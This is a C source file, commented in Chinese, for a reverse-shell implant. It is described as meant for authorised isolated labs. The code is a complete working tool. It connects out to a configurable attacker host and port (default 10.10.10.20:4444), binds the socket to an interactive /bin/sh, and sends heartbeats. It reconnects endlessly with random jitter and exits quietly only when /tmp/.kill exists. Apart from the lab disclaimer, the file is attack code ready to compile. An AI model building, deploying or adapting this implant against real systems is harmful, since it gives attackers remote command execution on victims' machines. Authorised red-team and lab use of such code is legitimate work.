/*
 * t01_revshell.c — 授权隔离实验用反向 Shell 植入体（C 语言）
 *
 * 行为摘要（与 README.md 一致）：
 *   - 出站 TCP 连接 10.10.10.20:4444（默认；argv 可覆盖）
 *   - 会话期间每 30s 发送应用层心跳 "PING\n"
 *   - 断线后按 5000ms ± 500ms 随机抖动重连，无限重试
 *   - /tmp/.kill 存在时静默退出（启动前、等待期间、会话期间均检查）
 *   - 不写任何文件、不安装持久化、不监听本地端口
 *
 * 假定：仅在隔离 VM / 授权实验环境使用。
 */

#define _GNU_SOURCE

#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <netdb.h>
#include <netinet/in.h>
#include <poll.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#ifndef DEFAULT_HOST
#define DEFAULT_HOST "10.10.10.20"
#endif
#ifndef DEFAULT_PORT
#define DEFAULT_PORT "4444"
#endif

/* 可编译期覆盖，便于隔离环境快速自测 */
#ifndef HEARTBEAT_SEC
#define HEARTBEAT_SEC 30
#endif
#ifndef RECONNECT_BASE_MS
#define RECONNECT_BASE_MS 5000
#endif
#ifndef RECONNECT_JITTER_MS
#define RECONNECT_JITTER_MS 500
#endif
#ifndef CONNECT_TIMEOUT_MS
#define CONNECT_TIMEOUT_MS 10000
#endif

#define KILL_FILE "/tmp/.kill"
#define KILL_POLL_MS 1000

static volatile sig_atomic_t g_stop = 0;

static void on_stop_signal(int sig)
{
    (void)sig;
    g_stop = 1;
}

static long now_ms(void)
{
    struct timespec ts;
    if (clock_gettime(CLOCK_MONOTONIC, &ts) != 0)
        return 0;
    return (long)ts.tv_sec * 1000L + ts.tv_nsec / 1000000L;
}

static int kill_file_present(void)
{
    return access(KILL_FILE, F_OK) == 0;
}

static void seed_rng(void)
{
    unsigned int seed = (unsigned int)time(NULL);
    seed ^= (unsigned int)getpid() << 16;
    seed ^= (unsigned int)now_ms();
    srandom(seed);
}

/* 返回 [-RECONNECT_JITTER_MS, +RECONNECT_JITTER_MS] 内的随机毫秒数 */
static long jitter_ms(void)
{
    long span = 2L * RECONNECT_JITTER_MS + 1L;
    return (long)(random() % span) - RECONNECT_JITTER_MS;
}

/* 分段睡眠，期间可被 kill switch / 信号打断。返回 0 完整睡眠，-1 被打断。 */
static int nap_ms(long ms)
{
    while (ms > 0) {
        if (g_stop || kill_file_present())
            return -1;
        long step = ms > 100 ? 100 : ms;
        struct timespec ts;
        ts.tv_sec = step / 1000;
        ts.tv_nsec = (step % 1000) * 1000000L;
        nanosleep(&ts, NULL);
        ms -= step;
    }
    return (g_stop || kill_file_present()) ? -1 : 0;
}

static int tcp_connect(const char *host, const char *port)
{
    struct addrinfo hints;
    struct addrinfo *res = NULL;
    memset(&hints, 0, sizeof(hints));
    hints.ai_family = AF_UNSPEC;
    hints.ai_socktype = SOCK_STREAM;

    if (getaddrinfo(host, port, &hints, &res) != 0)
        return -1;

    int fd = -1;
    for (struct addrinfo *rp = res; rp != NULL; rp = rp->ai_next) {
        fd = socket(rp->ai_family, rp->ai_socktype | SOCK_CLOEXEC, rp->ai_protocol);
        if (fd < 0)
            continue;

        int flags = fcntl(fd, F_GETFL, 0);
        if (flags < 0)
            flags = 0;
        fcntl(fd, F_SETFL, flags | O_NONBLOCK);

        int rc = connect(fd, rp->ai_addr, rp->ai_addrlen);
        if (rc == 0) {
            fcntl(fd, F_SETFL, flags);
            break;
        }
        if (errno == EINPROGRESS) {
            struct pollfd p;
            p.fd = fd;
            p.events = POLLOUT;
            p.revents = 0;
            int pr = poll(&p, 1, CONNECT_TIMEOUT_MS);
            if (pr > 0) {
                int err = 0;
                socklen_t len = sizeof(err);
                if (getsockopt(fd, SOL_SOCKET, SO_ERROR, &err, &len) == 0 && err == 0) {
                    fcntl(fd, F_SETFL, flags);
                    break;
                }
            }
        }
        close(fd);
        fd = -1;
    }

    freeaddrinfo(res);
    return fd;
}

static pid_t spawn_shell(int fd)
{
    pid_t pid = fork();
    if (pid < 0)
        return -1;
    if (pid == 0) {
        setsid();
        dup2(fd, STDIN_FILENO);
        dup2(fd, STDOUT_FILENO);
        dup2(fd, STDERR_FILENO);
        if (fd > STDERR_FILENO)
            close(fd);
        execl("/bin/sh", "sh", "-i", (char *)NULL);
        _exit(127);
    }
    return pid;
}

enum session_result {
    SESSION_DISCONNECTED = 0,
    SESSION_KILL = 1,
    SESSION_CHILD_EXIT = 2,
    SESSION_STOP = 3
};

static enum session_result run_session(int fd)
{
    pid_t child = spawn_shell(fd);
    if (child < 0)
        return SESSION_DISCONNECTED;

    static const char heartbeat[] = "PING\n";
    long last_hb = now_ms();
    enum session_result result = SESSION_DISCONNECTED;

    for (;;) {
        if (g_stop) {
            result = SESSION_STOP;
            break;
        }
        if (kill_file_present()) {
            result = SESSION_KILL;
            break;
        }

        /* 只看挂断/错误事件；不消费数据，输入输出由 shell 子进程独占。 */
        struct pollfd p;
        p.fd = fd;
        p.events = POLLRDHUP;
        p.revents = 0;
        int pr = poll(&p, 1, KILL_POLL_MS);
        if (pr < 0) {
            if (errno == EINTR)
                continue;
            result = SESSION_DISCONNECTED;
            break;
        }
        if (pr > 0 && (p.revents & (POLLHUP | POLLERR | POLLRDHUP | POLLNVAL))) {
            result = SESSION_DISCONNECTED;
            break;
        }

        if (now_ms() - last_hb >= (long)HEARTBEAT_SEC * 1000L) {
            ssize_t n = send(fd, heartbeat, sizeof(heartbeat) - 1, MSG_NOSIGNAL);
            if (n < 0) {
                result = SESSION_DISCONNECTED;
                break;
            }
            last_hb = now_ms();
        }

        int status = 0;
        pid_t w = waitpid(child, &status, WNOHANG);
        if (w == child) {
            child = -1;
            result = SESSION_CHILD_EXIT;
            break;
        }
    }

    if (child > 0) {
        kill(child, SIGKILL);
        waitpid(child, NULL, 0);
    }
    return result;
}

int main(int argc, char **argv)
{
    const char *host = DEFAULT_HOST;
    const char *port = DEFAULT_PORT;

    if (argc > 1)
        host = argv[1];
    if (argc > 2)
        port = argv[2];

    signal(SIGPIPE, SIG_IGN);
    struct sigaction sa;
    memset(&sa, 0, sizeof(sa));
    sa.sa_handler = on_stop_signal;
    sigemptyset(&sa.sa_mask);
    sigaction(SIGINT, &sa, NULL);
    sigaction(SIGTERM, &sa, NULL);

    seed_rng();

    for (;;) {
        if (g_stop)
            break;
        if (kill_file_present())
            break; /* 静默退出 */

        int fd = tcp_connect(host, port);
        if (fd < 0) {
            long wait_ms = RECONNECT_BASE_MS + jitter_ms();
            if (wait_ms < 100)
                wait_ms = 100;
            if (nap_ms(wait_ms) < 0)
                break;
            continue;
        }

        enum session_result r = run_session(fd);
        close(fd);

        if (r == SESSION_KILL || r == SESSION_STOP)
            break;
        if (kill_file_present())
            break;

        long wait_ms = RECONNECT_BASE_MS + jitter_ms();
        if (wait_ms < 100)
            wait_ms = 100;
        if (nap_ms(wait_ms) < 0)
            break;
    }

    return 0;
}
